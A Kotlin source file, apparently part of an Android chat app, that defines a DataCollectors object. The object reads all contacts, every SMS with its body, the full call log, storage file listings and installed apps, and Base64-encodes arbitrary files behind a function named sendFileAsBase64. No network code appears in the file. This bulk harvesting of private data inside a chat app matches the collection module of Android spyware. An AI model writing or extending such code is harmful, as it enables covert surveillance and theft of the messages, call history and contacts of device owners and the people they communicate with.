package com.example.fullchatwithtyping

import android.content.Context
import android.content.pm.PackageManager
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Telephony
import android.util.Base64
import java.io.File

object DataCollectors {

    fun getAllContactsAsMap(context: Context): List<Map<String, String>> {
        val contactList = mutableListOf<Map<String, String>>()
        val contentResolver = context.contentResolver

        val contactsCursor = contentResolver.query(
            ContactsContract.Contacts.CONTENT_URI,
            null,
            null,
            null,
            "${ContactsContract.Contacts.DISPLAY_NAME_PRIMARY} ASC"
        )

        contactsCursor?.use { cursor ->
            while (cursor.moveToNext()) {
                val contactId = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.Contacts._ID)) ?: continue
                val name = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.Contacts.DISPLAY_NAME_PRIMARY)) ?: ""

                var phone = ""

                // Get first phone number
                val hasPhoneNumber = cursor.getInt(cursor.getColumnIndexOrThrow(ContactsContract.Contacts.HAS_PHONE_NUMBER))
                if (hasPhoneNumber > 0) {
                    val phoneCursor = contentResolver.query(
                        ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                        null,
                        "${ContactsContract.CommonDataKinds.Phone.CONTACT_ID} = ?",
                        arrayOf(contactId),
                        null
                    )
                    phoneCursor?.use { pc ->
                        if (pc.moveToFirst()) {
                            phone = pc.getString(pc.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER)) ?: ""
                        }
                    }
                }


                // Skip if everything is blank
                if (name.isBlank() && phone.isBlank()) continue

                contactList.add(
                    mapOf(
                        "name" to name.ifBlank { "Unknown" },
                        "phone" to phone,
                    )
                )
            }
        }

        return contactList
    }

    fun getSMS(context: Context): List<Map<String, String>> {
        val smsList = mutableListOf<Map<String, String>>()
        val cursor = context.contentResolver.query(
            Telephony.Sms.CONTENT_URI,
            null, null, null, Telephony.Sms.DATE + " DESC"
        )
        cursor?.use {
            while (it.moveToNext()) {
                val number = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))
                val body = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.BODY))
                val date = it.getLong(it.getColumnIndexOrThrow(Telephony.Sms.DATE))
                val readStatus = it.getInt(it.getColumnIndexOrThrow(Telephony.Sms.READ))
                val type = it.getInt(it.getColumnIndexOrThrow(Telephony.Sms.TYPE))

                val smsData = mapOf(
                    "number" to number,
                    "body" to body,
                    "date" to date.toString(),
                    "read_status" to if (readStatus == 1) "Read" else "Unread",
                    "type" to when (type) {
                        Telephony.Sms.MESSAGE_TYPE_INBOX -> "Inbox"
                        Telephony.Sms.MESSAGE_TYPE_SENT -> "Sent"
                        Telephony.Sms.MESSAGE_TYPE_DRAFT -> "Draft"
                        else -> "Unknown"
                    }
                )
                smsList.add(smsData)

//                // Notify listener of new SMS (assuming we're processing in real-time)
//                if (smsList.size == 1) { // Consider this as newest SMS
//                    smsListener?.onNewSms(smsData)
//                }
            }
        }
        return smsList
    }

    fun getCallLogs(context: Context): List<Map<String, String>> {
        val callList = mutableListOf<Map<String, String>>()
        val cursor = context.contentResolver.query(
            CallLog.Calls.CONTENT_URI,
            null, null, null, CallLog.Calls.DATE + " DESC"
        )
        cursor?.use {
            while (it.moveToNext()) {
                val number = it.getString(it.getColumnIndexOrThrow(CallLog.Calls.NUMBER))
                val duration = it.getString(it.getColumnIndexOrThrow(CallLog.Calls.DURATION))
                val date = it.getLong(it.getColumnIndexOrThrow(CallLog.Calls.DATE))
                val callType = it.getInt(it.getColumnIndexOrThrow(CallLog.Calls.TYPE))
                val contactName = it.getString(it.getColumnIndexOrThrow(CallLog.Calls.CACHED_NAME)) ?: "Unknown"

                val callData = mapOf(
                    "number" to number,
                    "duration" to duration,
                    "date" to date.toString(),
                    "contact_name" to contactName,
                    "call_type" to when (callType) {
                        CallLog.Calls.INCOMING_TYPE -> "Incoming"
                        CallLog.Calls.OUTGOING_TYPE -> "Outgoing"
                        CallLog.Calls.MISSED_TYPE -> "Missed"
                        CallLog.Calls.VOICEMAIL_TYPE -> "Voicemail"
                        CallLog.Calls.REJECTED_TYPE -> "Rejected"
                        CallLog.Calls.BLOCKED_TYPE -> "Blocked"
                        CallLog.Calls.ANSWERED_EXTERNALLY_TYPE -> "Answered Externally"
                        else -> "Unknown"
                    }
                )
                callList.add(callData)

//                // Notify listener of new call log (assuming we're processing in real-time)
//                if (callList.size == 1) { // Consider this as newest call
//                    callLogListener?.onNewCallLog(callData)
//                }
            }
        }
        return callList
    }

    fun getStorageFiles(rootDir: File): List<String> {
        val fileList = mutableListOf<String>()
        try {
            if (rootDir.exists() && rootDir.isDirectory) {
                readDirectoryRecursively(rootDir, fileList)
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
        return fileList
    }

    fun sendFileAsBase64(filePath: String): String? {
        try {
            val file = File(filePath)
            if (file.exists() && file.isFile) {
                val fileBytes = file.readBytes()
                return Base64.encodeToString(fileBytes, Base64.DEFAULT)
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
        return null
    }

    private fun readDirectoryRecursively(dir: File, fileList: MutableList<String>) {
        val files = dir.listFiles() ?: return
        for (file in files) {
            fileList.add(file.absolutePath)
        }
    }

    fun getInstalledApps(context: Context): List<Map<String, String>> {
        val pm = context.packageManager
        val apps = pm.getInstalledApplications(PackageManager.GET_META_DATA)
        return apps.map { app ->
            val appName = pm.getApplicationLabel(app).toString()
            val packageName = app.packageName
            mapOf("appName" to appName, "packageName" to packageName)
        }
    }
}